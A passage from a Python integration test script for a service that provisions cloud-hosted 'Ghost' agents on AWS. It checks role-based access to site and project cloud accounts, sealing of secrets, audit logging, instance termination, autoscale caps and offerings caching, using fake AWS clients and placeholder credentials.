      cloudaws.cloud_hint(_ag(cloud_state="terminated"), _now) is None
      and cloudaws.cloud_hint(_ag(cloud_state="error"), _now) is None)
check("a naive created_at is read as UTC",
      cloudaws.cloud_hint(_ag(created_at=(_now - timedelta(minutes=30)).replace(tzinfo=None)),
                          _now) == cloudaws.NEVER_CONNECTED_HINT)

with connect() as _c:
    _c.execute("UPDATE agents SET created_at = now() - interval '20 minutes' "
               "WHERE id = %s", (CLOUD_AID,))
st, gl = call("/api/ghosts?project=CLOUD-1", token=admin)
_rows = gl if isinstance(gl, list) else (gl or {}).get("items") or (gl or {}).get("agents") or []
_stuck = next((x for x in _rows if x.get("id") == CLOUD_AID), {})
_fresh = [x for x in _rows if x.get("cloud_state") == "running" and x.get("id") != CLOUD_AID]
check("the ghost list carries cloud_hint on a ghost stuck 20 minutes",
      _stuck.get("cloud_hint") == cloudaws.NEVER_CONNECTED_HINT
      and _stuck.get("enrolled_pending") is True, str({k: v for k, v in _stuck.items()
                                                      if k.startswith(("cloud_", "enrolled"))}))
check("...and none on one launched moments ago",
      _fresh and all(x.get("cloud_hint") is None for x in _fresh),
      str([(x.get("id"), x.get("cloud_hint")) for x in _fresh]))

# =====================================================================
print("\n== the site account, and a project's override of it ==")
SITE = "/api/site/cloud"
SITE_SECRET = "cloudtest-site-secret-not-real-5555555555"
SITE_AKID = "AKID-CLOUDTEST-SITE"
call("/api/projects", "POST", {
    "code": "CLOUD-S3", "name": "Site account user",
    "members": [{"username": "bob", "role": "user"},
                {"username": "carol", "role": "viewer"}]}, token=admin)
call("/api/projects", "POST", {"code": "CLOUD-S4", "name": "Another on the site"},
     token=admin)
EFF3 = "/api/ghosts/cloud/effective?project=CLOUD-S3"

st, e = call(EFF3, token=bob)
check("effective with no account anywhere: not configured",
      st == 200 and (e or {}).get("configured") is False and e.get("scope") is None,
      f"status={st} {e}")
st, r = call("/api/ghosts/cloud/provision?project=CLOUD-S3", "POST", {"count": 1},
             token=admin)
check("provision with no account anywhere is 409 and says where to configure one",
      st == 409 and "Site settings" in json.dumps(r) and "project's settings" in json.dumps(r),
      f"status={st} {r}")
st, r = call("/api/ghosts/cloud/eip-headroom?project=CLOUD-S3", token=admin)
check("eip-headroom with no account anywhere is 409 with the same message",
      st == 409 and "Site settings" in json.dumps(r), f"status={st} {r}")

for who, tok in (("project user", bob), ("readonly", carol), ("non-member", dave)):
    st, _ = call(SITE, token=tok)
    check(f"{who} cannot read the site account", st == 403, f"status={st}")
    st, _ = call(SITE, "PUT", {"access_key_id": "AKID-HIJACK", "secret_key": "x" * 20},
                 token=tok)
    check(f"{who} cannot set the site account", st == 403, f"status={st}")
    st, _ = call(SITE, "DELETE", token=tok)
    check(f"{who} cannot delete the site account", st == 403, f"status={st}")
    st, _ = call(SITE + "/test", "POST", {}, token=tok)
    check(f"{who} cannot test the site account", st == 403, f"status={st}")
check("the refusals created nothing",
      q("SELECT count(*) FROM cloud_accounts WHERE project_id IS NULL")[0][0] == 0)

st, a = call(SITE, token=admin)
check("no site account yet reads as null", st == 200 and a is None, f"status={st} {a}")
st, a = call(SITE, "PUT", {"access_key_id": SITE_AKID, "secret_key": SITE_SECRET,
                           "region": "us-west-2", "max_instances": 2,
                           "ghost_memory_limit_mib": 1536,
                           "ghost_image": "example/ghost:test",
                           "server_url": "https://oddjob.acme.example"}, token=admin)
check("site admin PUT of the site account", st == 200 and (a or {}).get("scope") == "site"
      and a.get("secret_set") is True and a.get("region") == "us-west-2",
      f"status={st} {str(a)[:200]}")
check("the site secret is not in the response", SITE_SECRET not in json.dumps(a))
st, g = call(SITE, token=admin)
check("GET shows it, without the secret",
      st == 200 and (g or {}).get("access_key_id") == SITE_AKID
      and SITE_SECRET not in json.dumps(g), f"status={st}")
blob = q("SELECT secret_key_sealed FROM cloud_accounts WHERE project_id IS NULL")[0][0]
check("stored sealed, not in plaintext", blob and SITE_SECRET not in blob)
check("the site account change is audited",
      q("SELECT count(*) FROM audit_events WHERE action = 'cloud.site_account'")[0][0] == 1)
check("...and the secret is not in the audit log",
      q("SELECT count(*) FROM audit_events WHERE coalesce(detail,'') LIKE %s",
        (f"%{SITE_SECRET}%",))[0][0] == 0)
st, a = call(SITE, "PUT", {"access_key_id": SITE_AKID, "region": "us-west-2",
                           "max_instances": 2, "ghost_image": "example/ghost:test",
                           "server_url": "https://oddjob.acme.example"}, token=admin)
check("a second PUT updates the one site row, keeping the secret",
      st == 200 and a.get("secret_set") is True
      and q("SELECT count(*) FROM cloud_accounts WHERE project_id IS NULL")[0][0] == 1
      and q("SELECT secret_key_sealed FROM cloud_accounts WHERE project_id IS NULL")[0][0]
      == blob, f"status={st}")
try:
    with connect() as _c:
        _c.execute("INSERT INTO cloud_accounts (project_id,provider,region,instance_type,"
                   "ghost_image,max_instances,rotate_minutes,created_at,updated_at) "
                   "VALUES (NULL,'aws','us-east-1','t3.small','x',1,10,now(),now())")
    _dup = None
except Exception as e:  # noqa: BLE001
    _dup = e
check("the database refuses a second site account", _dup is not None, repr(_dup)[:120])

st, e = call(EFF3, token=bob)
check("with no override, effective is the site account (readable by a project user)",
      st == 200 and e.get("configured") is True and e.get("scope") == "site"
      and e.get("region") == "us-west-2" and e.get("max_instances") == 2
      and e.get("effective_server_url") == "https://oddjob.acme.example"
      and e.get("usable") is True, str(e))
check("...and carries no credential, not even the key id",
      SITE_SECRET not in json.dumps(e) and SITE_AKID not in json.dumps(e)
      and not any("key" in k or "secret" in k for k in e), str(sorted(e)))
check("projects inherit the site's memory limit", e.get("ghost_memory_limit_mib") == 1536)
st, _ = call("/api/ghosts/cloud/memory-limit?project=CLOUD-S3", "PUT", memory_body, token=admin)
check("the project memory setter cannot change the inherited site account", st == 409
      and call(EFF3, token=bob)[1].get("ghost_memory_limit_mib") == 1536)
st, _ = call(EFF3, token=carol)
check("a readonly member cannot read effective (user+)", st == 403, f"status={st}")
st, _ = call(EFF3, token=dave)
check("a non-member cannot read effective", st in (403, 404), f"status={st}")
st, a = call("/api/ghosts/cloud?project=CLOUD-S3", token=admin)
check("the project's own account (override) is still null", st == 200 and a is None, str(a))

ACCT3 = "/api/ghosts/cloud?project=CLOUD-S3"
st, _ = call(ACCT3, "PUT", {"access_key_id": "AKID-HIJACK", "secret_key": "x" * 20},
             token=bob)
check("a project user cannot set the override", st == 403, f"status={st}")
st, a = call(ACCT3, "PUT", {"access_key_id": "AKID-CLOUDTEST-P3", "secret_key": SECRET,
                            "region": "eu-west-1", "max_instances": 3,
                            "ghost_image": "example/ghost:test",
                            "server_url": "https://p3.acme.example"}, token=admin)
check("project admin sets an override", st == 200 and (a or {}).get("scope") == "project",
      f"status={st} {str(a)[:200]}")
st, e = call(EFF3, token=bob)
check("the override wins", e.get("scope") == "project" and e.get("region") == "eu-west-1"
      and e.get("effective_server_url") == "https://p3.acme.example", str(e))
st, e4 = call("/api/ghosts/cloud/effective?project=CLOUD-S4", token=admin)
check("...for that project only: another still uses the site account",
      e4.get("scope") == "site", str(e4))
st, _ = call(ACCT3, "DELETE", token=bob)
check("a project user cannot remove the override", st == 403, f"status={st}")
st, _ = call(ACCT3, "DELETE", token=admin)
check("project admin removes the override", st == 204, f"status={st}")
st, e = call(EFF3, token=bob)
check("removing it falls back to the site account", e.get("scope") == "site"
      and e.get("region") == "us-west-2", str(e))
check("...and the site account is untouched",
      q("SELECT count(*) FROM cloud_accounts WHERE project_id IS NULL")[0][0] == 1)


async def site_section():
    out = {}
    from sqlalchemy import select as _sel

    from app.routers.agents import kill_agent
    async with SessionLocal() as s:
        site = await cloudaws.site_account(s)
        p3 = (await s.execute(_sel(Project).where(Project.code == "CLOUD-S3"))).scalar_one()
        p4 = (await s.execute(_sel(Project).where(Project.code == "CLOUD-S4"))).scalar_one()
        root = (await s.execute(_sel(User).where(User.username == "root"))).scalar_one()
        out["eff3"] = (await cloudaws.effective_account(s, p3.id)).id == site.id
        # One launched for CLOUD-S4 on the site account...
        made = await cloudaws.provision(s, p4, site, 1,
                                        server_url="https://oddjob.acme.example",
                                        fleet=FakeFleet())
        a4 = made[0]
        out["launched_on_site"] = (a4.cloud_account_id == site.id
                                   and a4.cloud_state == "running"
                                   and a4.project_id == p4.id)
        # ...counts against CLOUD-S3's provision too: one budget.
        try:
            await cloudaws.check_ceiling(s, site, 2)
            out["ceiling"] = None
        except cloudaws.CloudError as e:
            out["ceiling"] = str(e)
        await cloudaws.check_ceiling(s, site, 1)        # 1 + 1 <= 2: allowed

        # A Ghost keeps the row it was launched on when the project's
        # effective account changes under it.
        mine = CloudAccount(project_id=p4.id, provider="aws", region="eu-west-1",
                            access_key_id="AKID-P4",
                            secret_key_sealed=cloudcrypto.seal_secret("p4-secret-not-real"))
        s.add(mine)
        await s.commit()
        out["eff4_now_project"] = (await cloudaws.effective_account(s, p4.id)).id == mine.id
        _, acct_for_agent = await cloud_router._agent_for_cloud(s, root, a4.id, "user")
        out["keeps_row"] = acct_for_agent.id == site.id

        # Cycle and the sweep reach Ghosts on the site account.
        f = FakeFleet()
        ip = await cloudaws.cycle_ip(s, a4, site, fleet=f)
        out["cycled"] = bool(ip) and a4.cloud_ip_cycles >= 1
        a4.cloud_eip_leaked = None
        stuck = "eipalloc-sitetest"
        AWS.addresses[stuck] = {"ip": "203.0.113.250", "assoc": None, "iid": None,
                                "tags": {"oddjob": "ghost"}}
        cloudaws._record_leak(a4, stuck, "test")
        await s.commit()
        res = await cloudaws.sweep_addresses(s, site, fleet_for_region=lambda r: FakeFleet())
        await s.refresh(a4)
        out["sweep"] = (stuck in res["released"], a4.cloud_eip_leaked, res)

        # Killing a cloud Ghost terminates it -- on the account it was
        # launched from, through the same route the UI, API and MCP use.
        real_ff = cloudaws.fleet_for
        used = []

        def fake_ff(account, region=None, fleet=None):
            used.append(account.id)
            return fleet or FakeFleet()
        cloudaws.fleet_for = fake_ff
        try:
            iid = a4.cloud_instance_id
            ao = await kill_agent(a4.id, pr=p4, user=root, session=s)
            await cloudaws.drain_followups()
            await s.refresh(a4)
            out["kill"] = (a4.status, a4.cloud_state, a4.retired_at is not None,
                           a4.cloud_eip_alloc_id, AWS.instances[iid]["state"], used[:],
                           ao.cloud_state)
            out["kill_audit"] = (await s.execute(_sel(AuditEvent.detail).where(
                AuditEvent.action == "ghost.kill").order_by(
                AuditEvent.id.desc()).limit(1))).scalar_one()

            # AWS refuses: the lockout stands, the failure is on the row.
            more = await cloudaws.provision(s, p4, site, 1,
                                            server_url="https://oddjob.acme.example",
                                            fleet=FakeFleet())
            b = more[0]
            bad = FakeFleet()
            bad.ec2.fail["terminate_instances"] = FakeClientError("UnauthorizedOperation")
            cloudaws.fleet_for = lambda account, region=None: bad
            await kill_agent(b.id, pr=p4, user=root, session=s)
            await s.refresh(b)
            out["kill_fail"] = (b.status, b.cloud_state, b.cloud_note, b.retired_at)
            out["kill_fail_audit"] = (await s.execute(_sel(AuditEvent.detail).where(
                AuditEvent.action == "ghost.kill").order_by(
                AuditEvent.id.desc()).limit(1))).scalar_one()
            # Killing again retries, and this time it goes.
            cloudaws.fleet_for = lambda account, region=None: FakeFleet()
            await kill_agent(b.id, pr=p4, user=root, session=s)
            await cloudaws.drain_followups()
            await s.refresh(b)
            out["kill_retry"] = (b.cloud_state, b.retired_at is not None)

            # A hand-deployed Ghost's kill never reaches the cloud.
            hand = Agent(project_id=p4.id, name="hand-deployed-1",
                         connection_mode="callback", target_os="linux",
                         status="offline", **cloudaws._mint_token()[1])
            s.add(hand)
            await s.commit()
            used.clear()
            cloudaws.fleet_for = fake_ff
            await kill_agent(hand.id, pr=p4, user=root, session=s)
            await s.refresh(hand)
            out["hand"] = (hand.status, hand.cloud_state, used[:])
        finally:
            cloudaws.fleet_for = real_ff
        out["site_id"] = site.id
        await s.delete(mine)
        await s.commit()
    return out


r = asyncio.run(site_section())
check("in-process, CLOUD-S3's effective account is the site row", r["eff3"])
check("a provision with no override launches on the site account", r["launched_on_site"])
check("the site ceiling counts Ghosts of every project using it",
      r["ceiling"] and "ceiling of 2" in r["ceiling"]
      and "across all projects" in r["ceiling"], str(r["ceiling"]))
check("an override set later makes it the effective account...", r["eff4_now_project"])
check("...but the running Ghost keeps the site row it was launched on", r["keeps_row"])
check("cycle works on a site-account Ghost", r["cycled"])
check("the sweep of the site account retries its Ghosts' recorded leaks",
      r["sweep"][0] and r["sweep"][1] is None, str(r["sweep"]))
st_, cs_, retired, alloc_, istate, used, out_state = r["kill"]
check("kill of a cloud Ghost disables it AND terminates the instance",
      st_ == "disabled" and cs_ == "terminated" and retired and alloc_ is None
      and istate in ("shutting-down", "terminated") and out_state == "terminated",
      str(r["kill"]))
check("...using the account it was launched on (site), not the new override",
      used and set(used) == {r["site_id"]}, str(used))
check("...and the kill is audited with the terminate",
      "terminated instance" in (r["kill_audit"] or "")
      and "Elastic IP released" in (r["kill_audit"] or ""), str(r["kill_audit"]))
st_, cs_, note, retired = r["kill_fail"]
check("a terminate AWS refuses: the ghost is still locked out",
      st_ == "disabled", str(r["kill_fail"]))
check("...the failure is on the row and in the audit line, not retired",
      cs_ == "error" and "terminate failed" in (note or "") and retired is None
      and "NOT terminated" in (r["kill_fail_audit"] or ""),
      f"{r['kill_fail']} {r['kill_fail_audit']}")
check("killing it again retries the terminate", r["kill_retry"] == ("terminated", True),
      str(r["kill_retry"]))
check("a hand-deployed Ghost's kill touches no cloud",
      r["hand"][0] == "disabled" and r["hand"][1] is None and r["hand"][2] == [],
      str(r["hand"]))

st, a = call(SITE, token=admin)
check("the site account's live_instances counts across projects",
      st == 200 and a.get("live_instances") == 0, str(a)[:200])
st, _ = call(SITE, "DELETE", token=admin)
check("site admin removes the site account", st == 204, f"status={st}")
st, e = call(EFF3, token=bob)
check("...and CLOUD-S3 has no account again", e.get("configured") is False, str(e))
check("the removal is audited",
      q("SELECT count(*) FROM audit_events WHERE action = 'cloud.site_account.delete'")[0][0]
      == 1)

# ======================================================================
print("\n== instance-size recommender (pure) ==")
# Keep only curated types offered in the INTERSECTION of the selected regions,
# annotated with vcpu/mem and a fleet-fit note.
_off = {"us-east-1": {"t3.small", "t3.medium", "c6i.large", "c6i.2xlarge"},
        "us-west-2": {"t3.small", "t3.medium", "c6i.2xlarge"}}
_rec = cloudaws.recommend_instance_types(
    _off, ["us-east-1", "us-west-2"], {"n": 0, "cores": None, "cpu_idle": None})
_names = [t["instance_type"] for t in _rec]
check("recommend: only types offered in EVERY selected region (intersection)",
      set(_names) == {"t3.small", "t3.medium", "c6i.2xlarge"}, str(_names))
check("recommend: c6i.large dropped - not offered in us-west-2", "c6i.large" not in _names)
check("recommend: curated order, annotated vcpu/mem/offered_regions/fit",
      _rec[0]["instance_type"] == "t3.small" and _rec[0]["vcpu"] == 2
      and _rec[0]["mem_gib"] == 2.0
      and _rec[0]["offered_regions"] == ["us-east-1", "us-west-2"]
      and isinstance(_rec[0]["fit"], str), str(_rec[:1]))
check("recommend: no telemetry -> a neutral fit note",
      "no fleet telemetry" in _rec[0]["fit"], _rec[0]["fit"])
check("recommend: an unreadable region (empty set) is left out, not zeroing all",
      {t["instance_type"] for t in cloudaws.recommend_instance_types(
          {"us-east-1": {"t3.small", "c6i.2xlarge"}, "eu-west-1": set()},
          ["us-east-1", "eu-west-1"], {"n": 0, "cores": None})}
      == {"t3.small", "c6i.2xlarge"})
check("recommend: nothing readable -> empty",
      cloudaws.recommend_instance_types({"x": set()}, ["x"], {"n": 0}) == [])
check("fit_note: bigger than a small fleet reads as more CPU",
      "more CPU" in cloudaws.fit_note(8, {"n": 3, "cores": 2.0, "cpu_idle": 0.5}))
check("fit_note: a hot fleet is flagged",
      "hot" in cloudaws.fit_note(8, {"n": 3, "cores": 2.0, "cpu_idle": 0.05}))
check("fit_note: matching the fleet",
      "matches" in cloudaws.fit_note(2, {"n": 2, "cores": 2.0, "cpu_idle": 0.5}))

# ======================================================================
print("\n== autoscaling panel: effective fields, recommended sizes, override ==")

OFFERED = {
    "us-east-1": {"t3.small", "t3.medium", "c6i.large", "c6i.xlarge", "c6i.2xlarge"},
    "us-west-2": {"t3.small", "t3.medium", "c6i.2xlarge"},
    "eu-west-1": {"t3.small", "t3.medium", "t3a.medium", "c6a.large", "c6i.large",
                  "c6i.xlarge", "c7i.xlarge", "m6i.large", "t3.large", "c6i.2xlarge"},
}


class OfferEc2(FakeEc2):
    def __init__(self, region):
        super().__init__(FakeAws(), [])
        self.region = region

    def describe_regions(self, AllRegions=False):
        return {"Regions": [{"RegionName": n, "OptInStatus": "opt-in-not-required"}
                            for n in OFFERED]}

    def describe_instance_type_offerings(self, LocationType="region", Filters=None,
                                         MaxResults=None, NextToken=None):
        want: set = set()
        for f in Filters or []:
            if f.get("Name") == "instance-type":
                want = set(f.get("Values") or [])
        have = OFFERED.get(self.region, set())
        got = sorted((want & have) if want else have)
        return {"InstanceTypeOfferings": [
            {"InstanceType": t, "LocationType": "region", "Location": self.region}
            for t in got]}


def offer_client(service, akid, secret, region):
    if service == "ec2":
        return OfferEc2(region)
    if service == "service-quotas":
        return FakeQuotas(False, 20)
    if service == "sts":
        return FakeSts(akid, secret)
    raise AssertionError(service)


async def autoscale_panel_section():
    out = {}
    real = cloudaws.aws_client
    cloudaws.aws_client = offer_client
    try:
        async with SessionLocal() as s:
            pr, acct = await _load(s)
            cloudaws.invalidate_offerings(acct.id)
            root = (await s.execute(
                select(User).where(User.username == "root"))).scalar_one()

            out["all"] = await cloud_router.instance_types(
                project=pr.code, regions="", pr=pr, session=s)
            out["sel"] = await cloud_router.instance_types(
                project=pr.code, regions="us-east-1,eu-west-1", pr=pr, session=s)

            out["put"] = await cloud_router.set_autoscale(
                cloud_router.AutoscaleIn(enabled=True, min=2, max=12,
                                         regions=["us-east-1", "us-west-2"],
                                         instance_type="c6i.xlarge"),
                fake_request(), project=pr.code, pr=pr, user=root, session=s)
            out["eff"] = await cloud_router.effective(
                fake_request(), project=pr.code, pr=pr, session=s)
            # Max 12 over the account's hard cap: the cap is lifted, or
            # the sweep's min(max_instances, max) would sit at the cap for ever.
            await s.refresh(acct)
            out["cap_after_12"] = acct.max_instances
            # Lowering Max never lowers the cap (it also bounds hand launches;
            # the sweep's ceiling pass does the draining).
            out["lower"] = await cloud_router.set_autoscale(
                cloud_router.AutoscaleIn(enabled=True, min=2, max=4,
                                         regions=["us-east-1", "us-west-2"],
                                         instance_type=""),
                fake_request(), project=pr.code, pr=pr, user=root, session=s)
            await s.refresh(acct)
            out["cap_after_4"] = acct.max_instances
            # An account that stored a Max above 100 before that bound existed
            # must still be switchable OFF: the panel resubmits the stored Max
            # when it disables. Accepted, and switching off lifts nothing.
            try:
                legacy = cloud_router.AutoscaleIn(enabled=False, min=1, max=500,
                                                  regions=[], instance_type="")
                out["off"] = await cloud_router.set_autoscale(
                    legacy, fake_request(), project=pr.code, pr=pr, user=root,
                    session=s)
            except Exception as e:                      # noqa: BLE001
                out["off"] = e
            await s.refresh(acct)
            out["cap_after_off"] = acct.max_instances

            # The unattended floor needs a server_url to dial; the background
            # sweep has no request to infer one from. Enabling autoscale pins
            # the URL THIS request resolves to -- but only a usable one. A
            # guessed http:// (no proxy headers) is left unset so the panel can
            # say so, rather than the floor dialing a dead address forever.
            acct.server_url = None
            await s.commit()
            out["pin_http"] = await cloud_router.set_autoscale(
                cloud_router.AutoscaleIn(enabled=True, min=1, max=None,
                                         regions=[], instance_type=""),
                fake_request(), project=pr.code, pr=pr, user=root, session=s)
            await s.refresh(acct)
            out["pin_http_url"] = acct.server_url
            # Behind the proxy the request resolves to https, so it IS pinned.
            acct.server_url = None
            await s.commit()
            out["pin_https"] = await cloud_router.set_autoscale(
                cloud_router.AutoscaleIn(enabled=True, min=1, max=None,
                                         regions=[], instance_type=""),
                fake_request(FWD), project=pr.code, pr=pr, user=root, session=s)
            await s.refresh(acct)
            out["pin_https_url"] = acct.server_url

            # Clone-from-site: a site account and a project with no override.
            prx = (await s.execute(
                select(Project).where(Project.code == "CLOUD-2"))).scalar_one()
            existing = await cloud_router._get_account(s, prx.id)
            if existing is not None:
                await s.delete(existing)
            for old in (await s.execute(select(CloudAccount).where(
                    CloudAccount.project_id.is_(None)))).scalars():
                await s.delete(old)
            await s.flush()
            site = CloudAccount(
                project_id=None, provider="aws", access_key_id="AKID-SITE-0001",
                secret_key_sealed=cloudcrypto.seal_secret("site-secret-not-real-0001"),
                region="us-east-1", instance_type="t3.small")
            s.add(site)
            await s.commit()
            out["before"] = await cloud_router._get_account(s, prx.id)
            out["clone_eff"] = await cloud_router.set_autoscale(
                cloud_router.AutoscaleIn(enabled=True, min=1, max=6, regions=[],
                                         instance_type=""),
                fake_request(), project=prx.code, pr=prx, user=root, session=s)
            own = await cloud_router._get_account(s, prx.id)
            out["own"] = None if own is None else {
                "scope_project": own.project_id == prx.id,
                "akid": own.access_key_id,
                "secret_ok": cloudcrypto.open_secret(own.secret_key_sealed)
                == "site-secret-not-real-0001",
                "autoscale": (own.autoscale_enabled, own.autoscale_min,
                              own.autoscale_max),
                "cap": own.max_instances}
            # Now over the cloned cap: only the project's override is lifted.
            await cloud_router.set_autoscale(
                cloud_router.AutoscaleIn(enabled=True, min=1, max=25, regions=[],
                                         instance_type=""),
                fake_request(), project=prx.code, pr=prx, user=root, session=s)
            await s.refresh(own)
            out["clone_cap_25"] = own.max_instances
            site2 = await cloudaws.site_account(s)
            out["site_cap"] = None if site2 is None else site2.max_instances
            out["site_untouched"] = (site2 is not None
                                     and site2.autoscale_enabled is False
                                     and site2.id == site.id)
            if own is not None:
                await s.delete(own)
            if site2 is not None:
                await s.delete(site2)
            await s.commit()
    finally:
        cloudaws.aws_client = real
    return out


r = asyncio.run(autoscale_panel_section())
_allnames = {t["instance_type"] for t in r["all"]["types"]}
check("instance-types: All Regions = intersection across every enabled region",
      _allnames == {"t3.small", "t3.medium", "c6i.2xlarge"}, str(_allnames))
check("instance-types: each carries vcpu, mem_gib, offered_regions and a fit note",
      bool(r["all"]["types"]) and all(
          {"vcpu", "mem_gib", "offered_regions", "fit"} <= set(t)
          for t in r["all"]["types"]), str(r["all"]["types"])[:300])
_sel = {t["instance_type"] for t in r["sel"]["types"]}
check("instance-types: a two-region pick intersects only those two",
      _sel == {"t3.small", "t3.medium", "c6i.large", "c6i.xlarge", "c6i.2xlarge"},
      str(_sel))
put = r["put"]
check("autoscale PUT: effective comes back with the new settings",
      put.configured is True and put.scope == "project"
      and put.autoscale_enabled is True and put.autoscale_min == 2
      and put.autoscale_max == 12 and put.instance_type == "c6i.xlarge"
      and put.autoscale_regions == ["us-east-1", "us-west-2"], str(put))
check("autoscale Max above the account's hard cap lifts max_instances to "
      "match (else the sweep's min(cap, max) silently stops at the cap)",
      r["cap_after_12"] == 12 and r["put"].max_instances == 12,
      f"cap={r['cap_after_12']} eff={r['put'].max_instances}")
try:
    cloud_router.AutoscaleIn(enabled=True, min=1, max=101)
    _over = None
except ValidationError as e:
    _over = str(e)
check("autoscale Max above 100 is refused: a lifted cap must stay one the "
      "account form (max_instances <= 100) can still save",
      _over is not None and "100" in _over, str(_over)[:200])
try:
    _at = cloud_router.AutoscaleIn(enabled=True, min=1, max=100).max
except ValidationError as e:
    _at = str(e)
check("autoscale Max of exactly 100 is accepted", _at == 100, str(_at))
check("lowering autoscale Max leaves the hard cap where it was",
      r["cap_after_4"] == 12 and r["lower"].autoscale_max == 4,
      f"cap={r['cap_after_4']} max={r['lower'].autoscale_max}")
check("switching autoscale OFF with a legacy stored Max above 100 is accepted "
      "(else autoscaling could never be turned off) and lifts no cap",
      getattr(r["off"], "autoscale_enabled", None) is False
      and r["cap_after_off"] == 12,
      f"off={r['off']!r:.160} cap={r['cap_after_off']}")
check("autoscale PUT: /effective reads the same back",
      r["eff"].autoscale_enabled is True and r["eff"].autoscale_min == 2
      and r["eff"].autoscale_max == 12, str(r["eff"]))
check("enabling autoscale over a GUESSED http:// URL pins nothing (floor would "
      "dial a dead address); the problem is surfaced instead",
      r["pin_http_url"] is None and r["pin_http"].server_url_problem is not None,
      f"url={r['pin_http_url']!r} problem={r['pin_http'].server_url_problem!r}")
check("enabling autoscale pins the request's https URL, so the unattended "
      "floor has a server to dial (fixes autoscale-on-but-empty-fleet)",
      r["pin_https_url"] == "https://oddjob.acme.example"
      and r["pin_https"].server_url_problem is None,
      f"url={r['pin_https_url']!r} problem={r['pin_https'].server_url_problem!r}")
check("clone: the project had no override before", r["before"] is None)
_own = r["own"]
check("clone: enabling on a site-only project creates a project override",
      _own is not None and _own["scope_project"] is True, str(_own))
check("clone: the sealed secret is carried over (openable), creds not re-typed",
      bool(_own) and _own["akid"] == "AKID-SITE-0001" and _own["secret_ok"] is True,
      str(_own))
check("clone: the autoscale settings are applied to the override",
      bool(_own) and _own["autoscale"] == (True, 1, 6), str(_own))
check("clone: the shared site account is left untouched", r["site_untouched"] is True)
check("clone: a Max of 6 under the cloned cap leaves it at the site's 10",
      (r["own"] or {}).get("cap") == 10, str(r["own"]))
check("clone: Max 25 lifts ONLY the project override's cap; the site's stays 10",
      r["clone_cap_25"] == 25 and r["site_cap"] == 10,
      f"project={r['clone_cap_25']} site={r['site_cap']}")


# A failed offerings read must NOT be cached: a transient AccessDenied (an IAM
# gap being fixed) would otherwise poison the (account, region) cache for an
# hour, so the panel keeps saying "instance types could not be read" long after
# the cause is gone. A region read successfully-empty IS cached and not retried.
async def offerings_cache_section():
    out = {}
    # region -> what describe_instance_type_offerings does this round:
    #   "raise"  -> an AccessDenied, as if the key may not read offerings
    #   "empty"  -> a successful read that offers none of the curated types
    #   a set    -> a successful read offering exactly those curated types
    plan: dict = {}
    calls: dict = {}

    class PlanEc2:
        def __init__(self, region):
            self.region = region

        def describe_instance_type_offerings(self, LocationType="region",
                                             Filters=None, MaxResults=None,
                                             NextToken=None):
            calls[self.region] = calls.get(self.region, 0) + 1
            act = plan.get(self.region, "empty")
            if act == "raise":
                raise FakeClientError("AccessDenied", "not authorized")
            want: set = set()
            for f in Filters or []:
                if f.get("Name") == "instance-type":
                    want = set(f.get("Values") or [])
            have = set() if act == "empty" else set(act)
            got = sorted((want & have) if want else have)
            return {"InstanceTypeOfferings": [
                {"InstanceType": t, "LocationType": "region", "Location": self.region}
                for t in got]}

    def plan_client(service, akid, secret, region):
        if service == "ec2":
            return PlanEc2(region)
        raise AssertionError(service)

    real = cloudaws.aws_client
    cloudaws.aws_client = plan_client
    try:
        async with SessionLocal() as s:
            pr, acct = await _load(s)
            cloudaws.invalidate_offerings(acct.id)
            # Round 1: us-east-1 read raises, us-west-2 reads successfully-empty.
            plan["us-east-1"] = "raise"
            plan["us-west-2"] = "empty"
            res1 = await cloudaws.instance_type_offerings(
                acct, ["us-east-1", "us-west-2"])
            out["r1_east"] = set(res1.get("us-east-1", {"SENTINEL"}))
            out["r1_west"] = set(res1.get("us-west-2", {"SENTINEL"}))
            out["east_cached_after_fail"] = (
                (acct.id, "us-east-1") in cloudaws._offerings_cache)
            out["west_cached_after_empty"] = (
                (acct.id, "us-west-2") in cloudaws._offerings_cache)
            # Round 2: the failed region now reads a real set, the empty region
            # would RAISE if asked -- but it is cached, so it must not be asked.
            plan["us-east-1"] = {"t3.small", "t3.medium"}
            plan["us-west-2"] = "raise"
            calls.clear()
            res2 = await cloudaws.instance_type_offerings(
                acct, ["us-east-1", "us-west-2"])
            out["r2_east"] = set(res2.get("us-east-1", set()))
            out["r2_west"] = set(res2.get("us-west-2", {"SENTINEL"}))
            out["east_retried"] = calls.get("us-east-1", 0)
            out["west_retried"] = calls.get("us-west-2", 0)
            cloudaws.invalidate_offerings(acct.id)
    finally:
        cloudaws.aws_client = real
    return out


oc = asyncio.run(offerings_cache_section())
check("offerings: a failed read returns empty for THIS call (note still shows)",
      oc["r1_east"] == set(), str(oc["r1_east"]))
check("offerings: a failed read is NOT written to the cache",
      oc["east_cached_after_fail"] is False, str(oc["east_cached_after_fail"]))
check("offerings: a successful-empty read IS cached",
      oc["west_cached_after_empty"] is True and oc["r1_west"] == set(),
      f"cached={oc['west_cached_after_empty']} set={oc['r1_west']}")
check("offerings: the next call RETRIES the failed region and returns the real set",
      oc["r2_east"] == {"t3.small", "t3.medium"} and oc["east_retried"] == 1,
      f"set={oc['r2_east']} calls={oc['east_retried']}")
check("offerings: the cached successful-empty region is NOT retried",
      oc["west_retried"] == 0 and oc["r2_west"] == set(),
      f"calls={oc['west_retried']} set={oc['r2_west']}")


print(f"\n{ok} passed, {fail} failed")
if fail:
    raise SystemExit(1)
